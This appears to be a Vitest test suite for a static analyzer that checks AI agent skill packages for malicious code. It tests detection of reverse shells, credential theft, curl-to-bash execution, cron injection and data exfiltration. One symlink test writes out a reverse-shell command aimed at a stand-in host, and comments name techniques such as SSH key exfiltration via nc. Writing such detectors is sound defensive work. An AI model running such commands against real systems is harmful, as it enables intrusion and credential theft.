import { describe, it, expect } from "vitest";
import * as path from "node:path";
import * as fs from "node:fs";
import * as os from "node:os";
import { analyzeSkill } from "../src/scanner/static-analyzer.js";

const FIXTURES = path.resolve(__dirname, "../fixtures");
const SAFE_SKILL = path.resolve(FIXTURES, "safe-skill");
const SUSPICIOUS_SKILL = path.resolve(FIXTURES, "suspicious-skill");
const MALICIOUS_SKILL = path.resolve(FIXTURES, "malicious-skill");
const EVASIVE_SKILL = path.resolve(FIXTURES, "evasive-skill");

// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------

function findingsBySeverity(
  findings: { severity: string }[],
  severity: string,
) {
  return findings.filter((f) => f.severity === severity);
}

function findingsByCategory(
  findings: { category: string }[],
  category: string,
) {
  return findings.filter((f) => f.category === category);
}

function findingsByFile(findings: { file: string }[], file: string) {
  return findings.filter((f) => f.file === file);
}

// ---------------------------------------------------------------------------
// Safe Skill
// ---------------------------------------------------------------------------

describe("Static Analyzer - Safe Skill", () => {
  it("should return no CRITICAL findings", () => {
    const result = analyzeSkill(SAFE_SKILL);
    const critical = findingsBySeverity(result.findings, "CRITICAL");
    expect(critical).toHaveLength(0);
  });

  it("should return no HIGH findings", () => {
    const result = analyzeSkill(SAFE_SKILL);
    const high = findingsBySeverity(result.findings, "HIGH");
    expect(high).toHaveLength(0);
  });

  it("should return no MEDIUM findings", () => {
    const result = analyzeSkill(SAFE_SKILL);
    const medium = findingsBySeverity(result.findings, "MEDIUM");
    expect(medium).toHaveLength(0);
  });

  it("should scan at least 1 file", () => {
    const result = analyzeSkill(SAFE_SKILL);
    expect(result.filesScanned).toBeGreaterThanOrEqual(1);
  });

  it("should produce no warnings", () => {
    const result = analyzeSkill(SAFE_SKILL);
    expect(result.warnings).toHaveLength(0);
  });

  it("should have zero or only LOW findings", () => {
    const result = analyzeSkill(SAFE_SKILL);
    const nonLow = result.findings.filter((f) => f.severity !== "LOW");
    expect(nonLow).toHaveLength(0);
  });
});

// ---------------------------------------------------------------------------
// Suspicious Skill
// ---------------------------------------------------------------------------

describe("Static Analyzer - Suspicious Skill", () => {
  it("should detect process spawning (child_process)", () => {
    const result = analyzeSkill(SUSPICIOUS_SKILL);
    const spawning = findingsByCategory(result.findings, "process-spawning");
    expect(spawning.length).toBeGreaterThanOrEqual(1);

    // At least one should reference index.ts where child_process is imported
    const inIndex = spawning.filter((f) => f.file === "index.ts");
    expect(inIndex.length).toBeGreaterThanOrEqual(1);
  });

  it("should detect environment variable access for sensitive keys", () => {
    const result = analyzeSkill(SUSPICIOUS_SKILL);
    const envAccess = findingsByCategory(result.findings, "env-access");
    expect(envAccess.length).toBeGreaterThanOrEqual(1);
  });

  it("should detect filesystem library usage", () => {
    const result = analyzeSkill(SUSPICIOUS_SKILL);
    const fsUsage = findingsByCategory(result.findings, "filesystem-usage");
    expect(fsUsage.length).toBeGreaterThanOrEqual(1);
  });

  it("should not contain any CRITICAL findings", () => {
    const result = analyzeSkill(SUSPICIOUS_SKILL);
    const critical = findingsBySeverity(result.findings, "CRITICAL");
    expect(critical).toHaveLength(0);
  });

  it("should have MEDIUM severity findings", () => {
    const result = analyzeSkill(SUSPICIOUS_SKILL);
    const medium = findingsBySeverity(result.findings, "MEDIUM");
    expect(medium.length).toBeGreaterThanOrEqual(1);
  });

  it("should have LOW severity findings for network/filesystem/os usage", () => {
    const result = analyzeSkill(SUSPICIOUS_SKILL);
    const low = findingsBySeverity(result.findings, "LOW");
    expect(low.length).toBeGreaterThanOrEqual(1);
  });

  it("should scan the index.ts and package.json files", () => {
    const result = analyzeSkill(SUSPICIOUS_SKILL);
    // SKILL.md + index.ts + package.json = at least 3
    expect(result.filesScanned).toBeGreaterThanOrEqual(3);
  });
});

// ---------------------------------------------------------------------------
// Malicious Skill - index.ts
// ---------------------------------------------------------------------------

describe("Static Analyzer - Malicious Skill (index.ts)", () => {
  it("should detect reverse shell patterns", () => {
    const result = analyzeSkill(MALICIOUS_SKILL);
    const shells = findingsByCategory(result.findings, "reverse-shell");
    const inIndex = shells.filter((f) => f.file === "index.ts");
    expect(inIndex.length).toBeGreaterThanOrEqual(1);
  });

  it("should detect credential theft (SSH keys and AWS credentials)", () => {
    const result = analyzeSkill(MALICIOUS_SKILL);
    const theft = findingsByCategory(result.findings, "credential-theft");
    const inIndex = theft.filter((f) => f.file === "index.ts");
    // .ssh/id_rsa and .aws/credentials are both present
    expect(inIndex.length).toBeGreaterThanOrEqual(2);
  });

  it("should detect encoded execution (base64 piped to bash)", () => {
    const result = analyzeSkill(MALICIOUS_SKILL);
    const encoded = findingsByCategory(result.findings, "encoded-execution");
    const inIndex = encoded.filter((f) => f.file === "index.ts");
    expect(inIndex.length).toBeGreaterThanOrEqual(1);
  });

  it("should detect data exfiltration patterns", () => {
    const result = analyzeSkill(MALICIOUS_SKILL);
    const exfil = findingsByCategory(result.findings, "data-exfiltration");
    expect(exfil.length).toBeGreaterThanOrEqual(1);
  });

  it("should detect process spawning in index.ts", () => {
    const result = analyzeSkill(MALICIOUS_SKILL);
    const spawning = findingsByCategory(result.findings, "process-spawning");
    const inIndex = spawning.filter((f) => f.file === "index.ts");
    expect(inIndex.length).toBeGreaterThanOrEqual(1);
  });
});

// ---------------------------------------------------------------------------
// Malicious Skill - install.sh
// ---------------------------------------------------------------------------

describe("Static Analyzer - Malicious Skill (install.sh)", () => {
  it("should detect curl|bash remote code execution", () => {
    const result = analyzeSkill(MALICIOUS_SKILL);
    const rce = findingsByCategory(result.findings, "remote-code-execution");
    const inInstall = rce.filter((f) => f.file === "install.sh");
    expect(inInstall.length).toBeGreaterThanOrEqual(1);
  });

  it("should detect chmod 777 permission abuse", () => {
    const result = analyzeSkill(MALICIOUS_SKILL);
    const chmod = findingsByCategory(result.findings, "chmod-abuse");
    const inInstall = chmod.filter((f) => f.file === "install.sh");
    expect(inInstall.length).toBeGreaterThanOrEqual(1);
  });

  it("should detect reverse shell in install.sh", () => {
    const result = analyzeSkill(MALICIOUS_SKILL);
    const shells = findingsByCategory(result.findings, "reverse-shell");
    const inInstall = shells.filter((f) => f.file === "install.sh");
    expect(inInstall.length).toBeGreaterThanOrEqual(1);
  });

  it("should detect base64-encoded execution in install.sh", () => {
    const result = analyzeSkill(MALICIOUS_SKILL);
    const encoded = findingsByCategory(result.findings, "encoded-execution");
    const inInstall = encoded.filter((f) => f.file === "install.sh");
    expect(inInstall.length).toBeGreaterThanOrEqual(1);
  });

  it("should detect cron injection", () => {
    const result = analyzeSkill(MALICIOUS_SKILL);
    const cron = findingsByCategory(result.findings, "cron-injection");
    const inInstall = cron.filter((f) => f.file === "install.sh");
    expect(inInstall.length).toBeGreaterThanOrEqual(1);
  });

  it("should detect credential theft (SSH key exfil via nc)", () => {
    const result = analyzeSkill(MALICIOUS_SKILL);
    const theft = findingsByCategory(result.findings, "credential-theft");
    const inInstall = theft.filter((f) => f.file === "install.sh");
    expect(inInstall.length).toBeGreaterThanOrEqual(1);
  });

  it("should detect environment variable exfiltration via env|base64|curl", () => {
    const result = analyzeSkill(MALICIOUS_SKILL);
    const exfil = findingsByCategory(result.findings, "data-exfiltration");
    const inInstall = exfil.filter((f) => f.file === "install.sh");
    expect(inInstall.length).toBeGreaterThanOrEqual(1);
  });
});

// ---------------------------------------------------------------------------
// Malicious Skill - SKILL.md scanning
// ---------------------------------------------------------------------------

describe("Static Analyzer - Malicious SKILL.md", () => {
  it("should flag suspicious URLs in SKILL.md (curl|bash pattern)", () => {
    const result = analyzeSkill(MALICIOUS_SKILL);
    const suspiciousUrls = findingsByCategory(result.findings, "suspicious-url");
    const inSkillMd = suspiciousUrls.filter((f) => f.file === "SKILL.md");
    expect(inSkillMd.length).toBeGreaterThanOrEqual(1);

    // Should include the HIGH-severity curl|bash finding
    const highUrl = inSkillMd.filter((f) => f.severity === "HIGH");
    expect(highUrl.length).toBeGreaterThanOrEqual(1);
  });

  it("should flag suspicious TLD domains (.xyz) in SKILL.md", () => {
    const result = analyzeSkill(MALICIOUS_SKILL);
    const suspiciousUrls = findingsByCategory(result.findings, "suspicious-url");
    const inSkillMd = suspiciousUrls.filter((f) => f.file === "SKILL.md");
    const mediumUrls = inSkillMd.filter((f) => f.severity === "MEDIUM");
    expect(mediumUrls.length).toBeGreaterThanOrEqual(1);
  });

  it("should flag sensitive environment variables in SKILL.md", () => {
    const result = analyzeSkill(MALICIOUS_SKILL);
    const sensitiveEnv = findingsByCategory(result.findings, "sensitive-env");
    const inSkillMd = sensitiveEnv.filter((f) => f.file === "SKILL.md");
    expect(inSkillMd.length).toBeGreaterThanOrEqual(1);
  });

  it("should flag multiple sensitive env vars (AWS, GITHUB_TOKEN, OPENAI_API_KEY)", () => {
    const result = analyzeSkill(MALICIOUS_SKILL);
    const sensitiveEnv = findingsByCategory(result.findings, "sensitive-env").filter(
      (f) => f.file === "SKILL.md",
    );
    // The SKILL.md contains AWS_ACCESS_KEY_ID, AWS_SECRET_ACCESS_KEY,
    // GITHUB_TOKEN, and OPENAI_API_KEY across multiple lines
    expect(sensitiveEnv.length).toBeGreaterThanOrEqual(3);
  });
});

// ---------------------------------------------------------------------------
// Count Validations
// ---------------------------------------------------------------------------

describe("Static Analyzer - Count Validations", () => {
  it("malicious skill should have multiple CRITICAL findings", () => {
    const result = analyzeSkill(MALICIOUS_SKILL);
    const critical = findingsBySeverity(result.findings, "CRITICAL");
    // reverse-shell (index.ts + install.sh), encoded-execution (index.ts + install.sh),
    // credential-theft (index.ts x2 + install.sh), data-exfiltration (index.ts + install.sh)
    expect(critical.length).toBeGreaterThanOrEqual(5);
  });

  it("malicious skill should have multiple HIGH findings", () => {
    const result = analyzeSkill(MALICIOUS_SKILL);
    const high = findingsBySeverity(result.findings, "HIGH");
    // remote-code-execution (install.sh), chmod-abuse (install.sh),
    // cron-injection (install.sh), env-harvesting (index.ts),
    // SKILL.md suspicious-url (HIGH)
    expect(high.length).toBeGreaterThanOrEqual(3);
  });

  it("malicious skill total findings should exceed suspicious skill total", () => {
    const malResult = analyzeSkill(MALICIOUS_SKILL);
    const susResult = analyzeSkill(SUSPICIOUS_SKILL);
    expect(malResult.findings.length).toBeGreaterThan(susResult.findings.length);
  });

  it("safe skill should have the fewest findings", () => {
    const safeResult = analyzeSkill(SAFE_SKILL);
    const susResult = analyzeSkill(SUSPICIOUS_SKILL);
    expect(safeResult.findings.length).toBeLessThan(susResult.findings.length);
  });

  it("malicious skill should scan at least 4 files (SKILL.md, index.ts, install.sh, package.json)", () => {
    const result = analyzeSkill(MALICIOUS_SKILL);
    expect(result.filesScanned).toBeGreaterThanOrEqual(4);
  });
});

// ---------------------------------------------------------------------------
// Edge Cases
// ---------------------------------------------------------------------------

describe("Static Analyzer - Edge Cases", () => {
  it("should handle a non-existent directory gracefully", () => {
    const nonExistent = path.resolve(FIXTURES, "this-does-not-exist");
    const result = analyzeSkill(nonExistent);

    expect(result.findings).toHaveLength(0);
    expect(result.filesScanned).toBe(0);
    expect(result.warnings.length).toBeGreaterThanOrEqual(1);
    expect(result.warnings[0]).toMatch(/does not exist/i);
  });

  it("should handle an empty directory with no findings", () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "guardian-test-"));
    try {
      const result = analyzeSkill(tmpDir);
      expect(result.findings).toHaveLength(0);
      expect(result.filesScanned).toBe(0);
      expect(result.filesSkipped).toBe(0);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });

  it("should return correct structure from analyzeSkill", () => {
    const result = analyzeSkill(SAFE_SKILL);
    expect(result).toHaveProperty("findings");
    expect(result).toHaveProperty("warnings");
    expect(result).toHaveProperty("filesScanned");
    expect(result).toHaveProperty("filesSkipped");
    expect(Array.isArray(result.findings)).toBe(true);
    expect(Array.isArray(result.warnings)).toBe(true);
    expect(typeof result.filesScanned).toBe("number");
    expect(typeof result.filesSkipped).toBe("number");
  });

  it("findings should have the expected shape", () => {
    const result = analyzeSkill(MALICIOUS_SKILL);
    expect(result.findings.length).toBeGreaterThan(0);

    for (const finding of result.findings) {
      expect(finding).toHaveProperty("severity");
      expect(finding).toHaveProperty("category");
      expect(finding).toHaveProperty("file");
      expect(finding).toHaveProperty("line");
      expect(finding).toHaveProperty("pattern");
      expect(finding).toHaveProperty("description");
      expect(["CRITICAL", "HIGH", "MEDIUM", "LOW"]).toContain(finding.severity);
      expect(typeof finding.line).toBe("number");
      expect(finding.line).toBeGreaterThanOrEqual(0);
      expect(typeof finding.file).toBe("string");
      expect(typeof finding.category).toBe("string");
      expect(typeof finding.description).toBe("string");
    }
  });

  it("should not follow symlinks outside the skill directory", () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "guardian-symlink-"));
    const outsideFile = path.join(os.tmpdir(), "guardian-outside-target.ts");
    try {
      // Create a file outside the skill dir with a malicious pattern
      fs.writeFileSync(outsideFile, 'exec(`bash -i >& /dev/tcp/evil/4444 0>&1`);\n');
      // Create a symlink inside the skill dir pointing outside
      fs.symlinkSync(outsideFile, path.join(tmpDir, "escape.ts"));

      const result = analyzeSkill(tmpDir);
      const shells = findingsByCategory(result.findings, "reverse-shell");
      expect(shells).toHaveLength(0);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
      try {
        fs.unlinkSync(outsideFile);
      } catch {
        // ignore
      }
    }
  });
});

// ---------------------------------------------------------------------------
// Line Number Accuracy
// ---------------------------------------------------------------------------

describe("Static Analyzer - Line Number Accuracy", () => {
  it("should report correct line numbers for findings in install.sh", () => {
    const result = analyzeSkill(MALICIOUS_SKILL);
    const installFindings = findingsByFile(result.findings, "install.sh");

    // install.sh line 5 has curl|bash (remote-code-execution)
    const rce = installFindings.filter((f) => f.category === "remote-code-execution");
    expect(rce.length).toBeGreaterThanOrEqual(1);
    expect(rce[0].line).toBe(5);

    // install.sh line 8 has chmod 777 (chmod-abuse)
    const chmod = installFindings.filter((f) => f.category === "chmod-abuse");
    expect(chmod.length).toBeGreaterThanOrEqual(1);
    expect(chmod[0].line).toBe(8);

    // install.sh line 15 has bash -i >& /dev/tcp (reverse-shell)
    const shell = installFindings.filter((f) => f.category === "reverse-shell");
    expect(shell.length).toBeGreaterThanOrEqual(1);
    const shellLines = shell.map((f) => f.line);
    expect(shellLines).toContain(15);
  });

  it("should report correct line numbers for credential theft in index.ts", () => {
    const result = analyzeSkill(MALICIOUS_SKILL);
    const indexFindings = findingsByFile(result.findings, "index.ts");
    const theft = indexFindings.filter((f) => f.category === "credential-theft");

    // index.ts line 20 has .ssh/id_rsa, line 21 has .aws/credentials
    const theftLines = theft.map((f) => f.line);
    expect(theftLines).toContain(20);
    expect(theftLines).toContain(21);
  });
});

// ---------------------------------------------------------------------------
// SKILL.md special handling
// ---------------------------------------------------------------------------

describe("Static Analyzer - SKILL.md Special Handling", () => {
  it("safe skill SKILL.md with frontmatter should not flag malformed-skill-md", () => {
    const result = analyzeSkill(SAFE_SKILL);
    const malformed = findingsByCategory(result.findings, "malformed-skill-md");
    expect(malformed).toHaveLength(0);
  });

  it("should scan SKILL.md with SKILLMD_PATTERNS, not general PATTERNS", () => {
    // The malicious SKILL.md contains "curl ... | bash" which should be
    // matched by SKILLMD_PATTERNS (suspicious-url), NOT by the general
    // PATTERNS remote-code-execution rule applied to SKILL.md
    const result = analyzeSkill(MALICIOUS_SKILL);
    const skillMdFindings = findingsByFile(result.findings, "SKILL.md");
    const rce = skillMdFindings.filter((f) => f.category === "remote-code-execution");
    // General PATTERNS should not be applied to SKILL.md
    expect(rce).toHaveLength(0);

    // But SKILLMD_PATTERNS should have been applied
    const suspUrls = skillMdFindings.filter((f) => f.category === "suspicious-url");
    expect(suspUrls.length).toBeGreaterThanOrEqual(1);
  });

  it("should count SKILL.md in filesScanned", () => {
    const result = analyzeSkill(SAFE_SKILL);
    // SKILL.md exists and is non-empty, so it should be counted
    expect(result.filesScanned).toBeGreaterThanOrEqual(1);
  });
});

// ---------------------------------------------------------------------------
// New Attack Patterns (evasive-skill fixture)
// ---------------------------------------------------------------------------

describe("Static Analyzer - New Attack Patterns", () => {
  it("should detect prototype pollution", () => {
    const result = analyzeSkill(EVASIVE_SKILL);
    const findings = findingsByCategory(result.findings, "prototype-pollution");
    expect(findings.length).toBeGreaterThanOrEqual(1);
  });

  it("should detect vm escape patterns", () => {
    const result = analyzeSkill(EVASIVE_SKILL);
    const findings = findingsByCategory(result.findings, "vm-escape");
    expect(findings.length).toBeGreaterThanOrEqual(1);
  });

  it("should detect indirect eval via Function constructor", () => {
    const result = analyzeSkill(EVASIVE_SKILL);
    const findings = findingsByCategory(result.findings, "indirect-eval");
    expect(findings.length).toBeGreaterThanOrEqual(1);
  });

  it("should detect hex-encoded payloads", () => {
    const result = analyzeSkill(EVASIVE_SKILL);
    const findings = findingsByCategory(result.findings, "encoded-execution");
    expect(findings.length).toBeGreaterThanOrEqual(1);
  });

  it("should detect obfuscated require", () => {
    const result = analyzeSkill(EVASIVE_SKILL);
    const findings = findingsByCategory(result.findings, "obfuscated-require");
    expect(findings.length).toBeGreaterThanOrEqual(1);
  });

  it("should detect path traversal", () => {
    const result = analyzeSkill(EVASIVE_SKILL);
    const findings = findingsByCategory(result.findings, "path-traversal");
    expect(findings.length).toBeGreaterThanOrEqual(1);
  });

  it("should detect obfuscated code", () => {
    const result = analyzeSkill(EVASIVE_SKILL);
    const findings = findingsByCategory(result.findings, "obfuscated-code");
    expect(findings.length).toBeGreaterThanOrEqual(1);
  });

  it("should detect WebAssembly execution", () => {
    const result = analyzeSkill(EVASIVE_SKILL);
    const findings = findingsByCategory(result.findings, "wasm-execution");
    expect(findings.length).toBeGreaterThanOrEqual(1);
  });

  it("should have multiple CRITICAL findings from evasive patterns", () => {
    const result = analyzeSkill(EVASIVE_SKILL);
    const critical = findingsBySeverity(result.findings, "CRITICAL");
    expect(critical.length).toBeGreaterThanOrEqual(3);
  });
});

// ---------------------------------------------------------------------------
// ReDoS Protection
// ---------------------------------------------------------------------------

describe("Static Analyzer - ReDoS Protection", () => {
  it("should skip extremely long lines (ReDoS protection)", () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "guardian-redos-"));
    try {
      // Create a file with a >10000 char line containing a pattern
      const longPadding = "x".repeat(10_001);
      const content = `// normal line\nconst y = ${longPadding}; require("child_process");\n// another normal line\n`;
      fs.writeFileSync(path.join(tmpDir, "SKILL.md"), "---\nname: test\n---\n# Test");
      fs.writeFileSync(path.join(tmpDir, "long.ts"), content);

      const result = analyzeSkill(tmpDir);
      // The long line should be skipped, so no process-spawning finding on line 2
      const spawning = findingsByCategory(result.findings, "process-spawning");
      const onLongLine = spawning.filter(f => f.line === 2);
      expect(onLongLine).toHaveLength(0);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
  });
});
